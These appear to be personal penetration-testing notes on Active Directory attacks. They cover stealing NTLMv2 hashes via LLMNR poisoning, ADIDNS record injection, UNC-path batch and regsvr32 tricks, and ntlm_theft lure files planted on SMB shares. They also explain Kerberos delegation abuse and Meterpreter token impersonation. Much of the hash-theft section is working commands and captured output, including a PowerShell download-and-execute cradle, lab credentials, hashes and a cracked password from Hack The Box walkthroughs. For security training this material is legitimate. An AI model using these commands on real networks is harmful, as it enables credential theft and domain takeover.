


# STEALING NTLMv2 HASHES

https://0xdf.gitlab.io/2019/01/13/getting-net-ntlm-hases-from-windows.html#
https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/

### LLMNR

![alt text](https://0xdfimages.gitlab.io/img/responder-llmnr-poison.gif)

![alt text](https://0xdfimages.gitlab.io/img/1546870562452.webp)

We’ve captured a challenge/response, and that’s something I can crack.

You might say “sure, but in the real world, how often are people visiting non-existing hosts?” That’s fair, but on a large network, the odds that if you wait long enough someone will make a typo in a share name are pretty good.



### ADIDNS (Active Directory Integrated DNS)
#### Add DNS record -> Capture Net-NTLMv2 hash

##### DNSUpdate.py

[Download](https://github.com/Sagar-Jangam/DNSUpdate)

A python script to aid Responder in gathering more hashes even from different VLANs, which by default is not possible with Responder. The scripts does so by updating DNS entries in ADIDNS zones. The script requires a set of valid domain credentials (User account/ Machine account with a password or hash) to update the ADIDNS zones

**Attack Scenerio**


[More](https://www.hackingarticles.in/intelligence-hackthebox-walkthrough/)

```
# Check web server status. Scheduled to run every 5min
Import-Module ActiveDirectory 
foreach($record in Get-ChildItem "AD:DC=intelligence.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=intelligence,DC=htb" | Where-Object Name -like "web*")  {
  try {
    $request = Invoke-WebRequest -Uri "http://$($record.Name)" -UseDefaultCredentials
    if(.StatusCode -ne 200) {
      Send-MailMessage -From 'Ted Graves <Ted.Graves@intelligence.htb>' -To 'Ted Graves <Ted.Graves@intelligence.htb>' -Subject "Host: $($record.Name) is down"
    }
  } catch {}
}
```
During Enumeraion we found a Powershell script which makes HTTP web request to web servers in every 5 mins to check if they are up with 200 status. Its doing this using LDAP.

It was looking at AD entries where the object name started with `web` and finally sending out a WebRequest.

Now We need this WebRequest to reach our machine instead and for that we need to add a DNS record that points to us, so that we can capture auth request.

We can do this using tool `dnsupdate.py` . [Download](https://github.com/Sagar-Jangam/DNSUpdate)

```
usage: DNSUpdate.py [-h] [-DNS DNS] [-u USER] [-p PASSWORD] [-a ACTION] [-r RECORD] [-d DATA]
                    [-l LOGFILE]
```

1. Adding our DNS record startting with `web` ie web-doshi and the `data` ie the IP which we want it to resolve to (ie our server) with compromised user and password.

```
└─$ python3 dnsupdate.py -DNS 10.10.10.248 -u 'intelligence.htb\Tiffany.Molina' -p NewIntelligenceCorpUser9876 -a ad -r web-doshi -d 10.10.14.6
Connecting to host...
Binding to host
Bind OK
/home/kali/DNS/dnsupdate.py:58: DeprecationWarning: please use dns.resolver.Resolver.resolve() instead
  res = dnsresolver.query(zone, 'SOA')
Adding the record
{'result': 0, 'description': 'success', 'dn': '', 'message': '', 'referrals': None, 'type': 'addResponse'}

```

2. Now we will start `Responder`, to check if any authentication request comes to us on our server.
```
└─$ sudo responder -I tun0
```
After 5 mins
```

[+] Listening for events...                                                                                                                                                                 

[HTTP] NTLMv2 Client   : 10.10.10.248
[HTTP] NTLMv2 Username : intelligence\Ted.Graves
[HTTP] NTLMv2 Hash     : Ted.Graves::intelligence:027e553ebec05e90:B5039117303BB668F6162E9F1ABF79DA:010100000000000012E93B23CFA3DB01263B05823FE6B6B30000000002000800560055004F00540001001E00570049004E002D004800340037003600430037004900510045004200480004001400560055004F0054002E004C004F00430041004C0003003400570049004E002D00480034003700360043003700490051004500420048002E00560055004F0054002E004C004F00430041004C0005001400560055004F0054002E004C004F00430041004C000800300030000000000000000000000000200000F938EB86F40FFFD807CB3DEFDC5BE8B3D2C135A71741DA03187591BE3CC06B8F0A0010000000000000000000000000000000000009003E0048005400540050002F007700650062002D0064006F007300680069002E0069006E00740065006C006C006900670065006E00630065002E006800740062000000000000000000    
[*] Skipping previously captured hash for intelligence\Ted.Graves
```

##### DNStool.py

Add/modify/delete Active Directory Integrated DNS records via LDAP.

We can also do the same Attack Secenio using tool `dnstool.py` that comes with `Krbrelayx` . [Download](https://github.com/dirkjanm/krbrelayx)

But its giving error - dns.resolver.NXDOMAIN: The DNS query name does not exist: intelligence.htb.

DNStool.py [More](https://0xdf.gitlab.io/2021/11/27/htb-intelligence.html#capture-hash)


### Regsvr32

regsvr32 is a command-line utility in Windows used for registering and unregistering DLLs and ActiveX controls in the Windows Registry. 

```
regsvr32 /s /u /i://35.164.153.224/@OsandaMalith scrobj.dll
```

![alt text](https://i0.wp.com/osandamalith.com/wp-content/uploads/2017/03/regsvr32.png?ssl=1)

### Batch

There are many possible ways you can explore

```
echo 1 > //192.168.0.1/abc
pushd \\192.168.0.1\abc
cmd /k \\192.168.0.1\abc
cmd /c \\192.168.0.1\abc
start \\192.168.0.1\abc
mkdir \\192.168.0.1\abc
type\\192.168.0.1\abc
dir\\192.168.0.1\abc
find, findstr, [x]copy, move, replace, del, rename and many more!
```

![alt text](https://i0.wp.com/osandamalith.com/wp-content/uploads/2017/03/batch.png?ssl=1)

### SMB Write Access

https://0xdf.gitlab.io/2023/05/06/htb-flight.html#capture-netntlmv2

In addition to the read access, S.Moon has write access to Shared:
```
oxdf@hacky$ crackmapexec smb flight.htb -u S.Moon -p 'S@Ss!K@*t13' --shares
SMB         flight.htb      445    G0               [*] Windows 10.0 Build 17763 (name:G0) (domain:flight.htb) (signing:True) (SMBv1:False)
SMB         flight.htb      445    G0               [+] flight.htb\S.Moon:S@Ss!K@*t13 
SMB         flight.htb      445    G0               [+] Enumerated shares
SMB         flight.htb      445    G0               Share           Permissions     Remark
SMB         flight.htb      445    G0               -----           -----------     ------
SMB         flight.htb      445    G0               ADMIN$                          Remote Admin
SMB         flight.htb      445    G0               C$                              Default share
SMB         flight.htb      445    G0               IPC$            READ            Remote IPC
SMB         flight.htb      445    G0               NETLOGON        READ            Logon server share 
SMB         flight.htb      445    G0               Shared          READ,WRITE      
SMB         flight.htb      445    G0               SYSVOL          READ            Logon server share 
SMB         flight.htb      445    G0               Users           READ            
SMB         flight.htb      445    G0               Web             READ  
```

With write access we can upload files that may act as a legitimate visiting user trying to authenticate out Attacker host, we can do that using [ntlm_theft](https://github.com/Greenwolf/ntlm_theft)

I’ll use ntml_theft.py to create all the files:

```
oxdf@hacky$ python ntlm_theft.py -g all -s 10.10.14.6 -f 0xdf
Created: 0xdf/0xdf.scf (BROWSE TO FOLDER)
Created: 0xdf/0xdf-(url).url (BROWSE TO FOLDER)
Created: 0xdf/0xdf-(icon).url (BROWSE TO FOLDER)
Created: 0xdf/0xdf.lnk (BROWSE TO FOLDER)
Created: 0xdf/0xdf.rtf (OPEN)
Created: 0xdf/0xdf-(stylesheet).xml (OPEN)
Created: 0xdf/0xdf-(fulldocx).xml (OPEN)
Created: 0xdf/0xdf.htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: 0xdf/0xdf-(includepicture).docx (OPEN)
Created: 0xdf/0xdf-(remotetemplate).docx (OPEN)
Created: 0xdf/0xdf-(frameset).docx (OPEN)
Created: 0xdf/0xdf-(externalcell).xlsx (OPEN)
Created: 0xdf/0xdf.wax (OPEN)
Created: 0xdf/0xdf.m3u (OPEN IN WINDOWS MEDIA PLAYER ONLY)
Created: 0xdf/0xdf.asx (OPEN)
Created: 0xdf/0xdf.jnlp (OPEN)
Created: 0xdf/0xdf.application (DOWNLOAD AND OPEN)
Created: 0xdf/0xdf.pdf (OPEN AND ALLOW)
Created: 0xdf/zoom-attack-instructions.txt (PASTE TO CHAT)
Created: 0xdf/Autorun.inf (BROWSE TO FOLDER)
Created: 0xdf/desktop.ini (BROWSE TO FOLDER)
Generation Complete.
```

Connecting from the directory with the ntlm_theft output, I’ll upload all of them to the share:
```
oxdf@hacky$ smbclient //flight.htb/shared -U S.Moon 'S@Ss!K@*t13'
Try "help" to get a list of possible commands.
smb: \> prompt false
smb: \> mput *
NT_STATUS_ACCESS_DENIED opening remote file \0xdf-(frameset).docx
putting file 0xdf.jnlp as \0xdf.jnlp (0.7 kb/s) (average 0.7 kb/s)
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.asx
putting file 0xdf.application as \0xdf.application (6.0 kb/s) (average 3.3 kb/s)
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.htm
putting file desktop.ini as \desktop.ini (0.2 kb/s) (average 1.7 kb/s)
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.rtf
NT_STATUS_ACCESS_DENIED opening remote file \0xdf-(icon).url
putting file 0xdf-(stylesheet).xml as \0xdf-(stylesheet).xml (0.6 kb/s) (average 1.5 kb/s)
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.wax
NT_STATUS_ACCESS_DENIED opening remote file \zoom-attack-instructions.txt
NT_STATUS_ACCESS_DENIED opening remote file \0xdf-(includepicture).docx
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.scf
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.m3u
NT_STATUS_ACCESS_DENIED opening remote file \0xdf-(url).url
NT_STATUS_ACCESS_DENIED opening remote file \0xdf-(remotetemplate).docx
NT_STATUS_ACCESS_DENIED opening remote file \Autorun.inf
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.pdf
putting file 0xdf-(fulldocx).xml as \0xdf-(fulldocx).xml (156.1 kb/s) (average 40.2 kb/s)
NT_STATUS_ACCESS_DENIED opening remote file \0xdf-(externalcell).xlsx
NT_STATUS_ACCESS_DENIED opening remote file \0xdf.lnk
smb: \> ls
  .                                   D        0  Fri Oct 28 21:22:19 2022
  ..                                  D        0  Fri Oct 28 21:22:19 2022
  0xdf-(fulldocx).xml                 A    72584  Fri Oct 28 21:22:19 2022
  0xdf-(stylesheet).xml               A      162  Fri Oct 28 21:22:18 2022
  0xdf.application                    A     1649  Fri Oct 28 21:22:17 2022
  0xdf.jnlp                           A      191  Fri Oct 28 21:22:16 2022
  desktop.ini                         A       46  Fri Oct 28 21:22:17 2022

                7706623 blocks of size 4096. 3748999 blocks available
```

Interestingly, a bunch are blocked. But a few do make it.

With responder still running, after a minute or two there’s a hit from C.Bum:

```
[SMB] NTLMv2-SSP Client   : ::ffff:10.10.11.187
[SMB] NTLMv2-SSP Username : flight.htb\c.bum
[SMB] NTLMv2-SSP Hash     : c.bum::flight.htb:01f43be12046b7a8:8ADA90E6C9FD9597A77028B01332FA06:010100000000000080C2A3C1D8EAD801955E5614E82C877C000000000200080030004A004300330001001E00570049004E002D005200530054005200310047004200510038003600350004003400570049004E002D00520053005400520031004700420051003800360035002E0030004A00430033002E004C004F00430041004C000300140030004A00430033002E004C004F00430041004C000500140030004A00430033002E004C004F00430041004C000700080080C2A3C1D8EAD80106000400020000000800300030000000000000000000000000300000B1315E28BC96528147F3929B329DC4FE9D27ADEB96DF3BCF9F6C892CCB4443D80A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E00310030002E00310034002E0036000000000000000000
```

Now we can crack it , hashcat with rockyou will quickly return the password “Tikkycoll_431012284”:
```
hashcat c.bum-net-ntlmv2 /usr/share/wordlists/rockyou.tx
```
```
oxdf@hacky$ crackmapexec smb flight.htb -u c.bum -p 'Tikkycoll_431012284'
SMB         flight.htb      445    G0               [*] Windows 10.0 Build 17763 (name:G0) (domain:flight.htb) (signing:True) (SMBv1:False)
SMB         flight.htb      445    G0               [+] flight.htb\c.bum:Tikkycoll_431012284
```


# Good Theory

# PowerShell

Powershell provides access to almost everythin in a Windows platform and Active Directory environment.

It is based on .NET framework and is tightly integreated with Windows.

Note - Powershell is no the blue screen powershell.exe which you run, it is actually `system.Management.Automation.dll`. The blue console which you run is just one of the way to execute powershell.

Windows Powershell - powershell that comes with Windows platform
Powershell Core - it is platform independent

**Load PowerShell Module**

1. Using dot sourcing
```
> . C:\AD\Tools\PowerView.ps1
```
2. Using Import-Module
```
Import-Module C:\AD\Tools\PowerView.ps1
```
3. All commands in a module can be listed with:
```
Get-Command -Module <modulename>
```
**Load Powershell Module Remotely**

To load remotely we can use `Download execute cradle`

Old and Lengthy way using 
```
iex (New-Object Net.WebClient).DownloadString('http://webserver/payload.ps1')
```
Basically what we are doing above is, we are creating an object of .NET class called Net.WebClient which contains a method called DownloadString which downloads the powershell script in memory which (iex) ie Invoke Expression can execute

From PS3 onwards    
```
iex (iwr 'http://webserver/payload.ps1')
```






## Kerberos

A simplified overview of Kerberos:

1. When users log in, they encrypt a piece of information (a timestamp) with an encryption key derived from their password, to prove to the authentication server that they know the password. This step is called “preauthentication”.

2. In Active Directory environments, the authentication server is a domain controller.

3. DC then checks the clock skew between the user’s timestamp and the DC timestamp (skew should not be more than 5 minutes by default).Upon successful preauthentication, the authentication server provides the user with a ticket-granting-ticket (TGT), which is valid for a limited time. TGT is encrypted and signed with NTLM hash of krbtgt (krbtgt account made specifically for this purpose)

4. When a user wishes to authenticate to a certain service, the user presents the TGT to the authentication server. If the TGT is valid, the user receives a ticket-granting service (TGS), also known as a “service ticket”, from the authentication server. note the TGS is encrypted with the NTLM hash of the requested service’s service account, requested service can decrypt the TGS as the service knows its own NTLM hash

5. The user can then present the TGS to the service they want to access, and the service can authenticate the user and make authorisation decisions based on the data contained in the TGS.

![alt text](https://shenaniganslabs.io/images/TrustedToAuthForDelegationWho/Diagrams/Kerberos101.png)

## Kerberos Delegations

Delegation in Active Directory allows a service to authenticate on behalf of a user, enabling seamless authentication across multiple services.

There are three types of delegation

1. `Unconstrained Delegation`: Any service running on the delegated machine can impersonate users without restrictions.
2. `Constrained Delegation`: The delegation is restricted to specific services, limiting potential abuse.
3. `Resource-Based Constrained Delegation (RBCD)`: Introduced in Windows Server 2012, RBCD enables a resource (e.g., a server) to define which accounts can delegate to it.

### UnConstrained Delegation
Consider there is a web server (ie service account) which needs to impersonate a user to connect mysql service. This will normally happen when a user authenticates to web server using kerberos or other protocol and user wants to access data from mysql service.

When user will authenticate to the web server service, this service will  request TGS for sql service on behalf of users TGT to Domain Controller, Now if Unconstrained Delegation is enabled on web server, the DC place's a copy of users TGT into the service ticket (ie TGS). The web server now opens this TGS and places user's TGT into LSASS for later use. The web server service account can now use this TGT without limitation.

**Attack Scenerio**
You can compromise the web server which hash TGT in LSASS for some user and can impersonate that user without any restriction.


### Constraint Delegation

Obviously unconstrained delegation can be quite dangerous in the hands of a careless admin. Microsoft realized this early on and released ‘constrained’ delegation with Windows 2003. 

In constrained delegation, the impersonation of services is restricted to a specific list of services ie specific service principal names (SPNs) only.

Constrained delegation enables administrators to configure which services an Active Directory user or computer account can delegate to and which authentication protocols can be used. It is configured on the Delegation tab for the AD object

When constrained delegation is set on an account, two things happen under the covers:

1. The userAccountControl attribute for the object is updated with the` “TRUSTED_TO_AUTHENTICATE_FOR_DELEGATION”` flag.
2. The` msDS-AllowedToDelegateTo` attribute is populated with the specified SPN.

The ‘service’ specified is a service principal name that the account is allowed to access while impersonating other users. This is HOST/PRIMARY.testlab.local in our below example.

The field of interest is `msds-allowedtodelegateto`, if a computer/user object has a userAccountControl value containing TRUSTED_TO_AUTH_FOR_DELEGATION then anyone who compromises that account can impersonate any user to the SPNs set in msds-allowedtodelegateto.


![alt text](https://miro.medium.com/v2/resize:fit:1100/format:webp/0*Wdt-V2-Q92EA1Gw5.png)
![alt text](https://miro.medium.com/v2/resize:fit:1100/format:webp/0*qEhdhQoqjLrSvBJH.png)


**Abuse Constraint Delegation**

[More](https://blog.netwrix.com/2023/04/21/attacking-constrained-delegation-to-elevate-access/)

In theory, constrained delegation limits the damage that could result if an AD account is compromised.  But constrained delegation can be abused.

An Attacker who compromises the plaintext password or password hash of an account that is configured with constrained delegation to a service can then he can impersonate any user in the environment to access that service.

To exploit constrained delegation, we need three key things:

1. A compromised account configured with constrained delegation
2. A target privileged account to impersonate when requesting access to the service (ie administrator )
3. Information of the machine hosting the service that we will be gaining access to (ie target DC or server)

**EXAMPLE Scenerio**

Let’s assume the following:

- We have compromised an account with local administrator privileges on a workstation.
- We used Mimikatz to get a password hash left in memory after a logon, and the associated account (the ‘notadmin’ account) has constrained delegation configured.

Thus, all we have so far is access to the one machine we have landed on and the password hash of an account configured for constrained delegation.

1.  First, let’s check the SPN's for which the constrained delegation of the ‘notadmin’ account is configured for. We can also get this information from bloodhound node info.

2. Now once we know that constrained delegation is configured for the X SPN on the Y Domain Controller.

5. Now we can request the ticket granting ticket (TGT) for the account with constrained delegation configured.

6. Now let’s find a good user to impersonate when accessing this service. This can be found from the member of "Domain Admins" group

6. Then execute the (TGS) ticket granting service request for the account we want to impersonate from Domain Admin group. and then access the target service.

7. Now we can use Pass the Ticket to gain access to the X service as one of the domain admin on the Y Domain Controller.


### Understanding RABCD

Delegation in Active Directory allows a service to authenticate on behalf of a user,  There are three types of delegation `Unconstrained Delegation`, Another was introduced in Windows 2003 called `Constrained Delegation` and there is on more introduced in Windows server 2012 called `Resource-Based Constrained Delegation (RBCD)`. In Unconstrained Delegation - Any service running on the delegated machine can impersonate users without restrictions. And in Constrained Delegation - The delegation is restricted to specific services, limiting potential abuse.

In Resource-Based Constrained Delegation (RBCD): Enables a resource (e.g., a server) to define which accounts can delegate to it.

Unlike other two delegation, RBCD is configured on the target machine (resource) instead of the user account. This makes it more flexible but also introduces risks when improperly configured

[More](https://www.hackingarticles.in/domain-escalation-resource-based-constrained-delegation/)

BloodHound helps identify delegation misconfigurations that can be exploited for RBCD attacks.
![alt text](https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEj43-CoTRyz0jRkeuOhfweO2XTmphinH6_EHox1NNgRzydOo2uMNdg9Vy8zh1F4GYAJ6PixeqADW8uWAEHy2oqDvqsYGvUGTb5t8_GcIzdFuecbrEjT0rDU2iXfLbXrny8jvho5llIaFHE0z1i8aob7LvXKk6S4hyphenhyphenpOhLIRaAzDr_9PbDrFM0MmwiWdqyXM/s16000/5.png)
![alt text](https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEi3C9lE6C15TgYfCJbThncMTlMGXdOepitC9sbwafybveULMIrqOB8rBcXRWidXEz8FG-ebCRvJgC952M7VCqAooJupQTaQSqmplHuDezoY8bWMJuN9VEFoV_mP5Ou-hqyN6S3OIfskcLm2nb_lcA27nieo46YjssGIHfk2-kvIiZQlCqgsDt444Msq6JL3/s16000/6.png)

**Rewrite DC’s AllowedToActOnBehalfOfOtherIdentity properties**

**Attack Scenerio**

If an attacker gains control over a Domain Controller computer object and modifies its delegation settings, they can effectively impersonate Domain Controller's privileged accounts, leading to full domain compromise.

This simply means that the compromised domain joined user who has write privilege (ie `GenericAll`) over a DC computer object can add a fake computer in that domain, and then (by abusing GenericAll rights) configure that DC to allow that fake machine to impersonate as DC. 

(by default, any user on domain joined computer can create add up to 10 machines to that domain, this is configured in the `ms-ds-machineaccountquota` attribute, which needs to be larger than 0.)

Note that A user or machine can be granted permission to act on behalf of other identities by modifying the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute of the target machine. In this case Fake computer can be granted permission to act on behalf of Domain Controller by changing Domain Controller's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute.

The User then uses fake machine account to requests a Kerberos Service Ticket for a privileged DC user (e.g., Administrator) using Service for User to Self (S4U2Self).

Then, it escalates the ticket using Service for User to Proxy (S4U2Proxy) to obtain access to DC$.


## All Potato Attacks

https://hideandsec.sh/books/windows-sNL/page/in-the-potato-family-i-want-them-all

## DACL

# MERPRETER

## Windows SeImpersonatePrivilege escalation
    
- Token Impersonation using Meterpreter Incognito module

    - `load incognito` > `list_tokens -u` > `impersonate_token "ATTACKDEFENSE\Administrator"`
        - In this we impersonate existing token
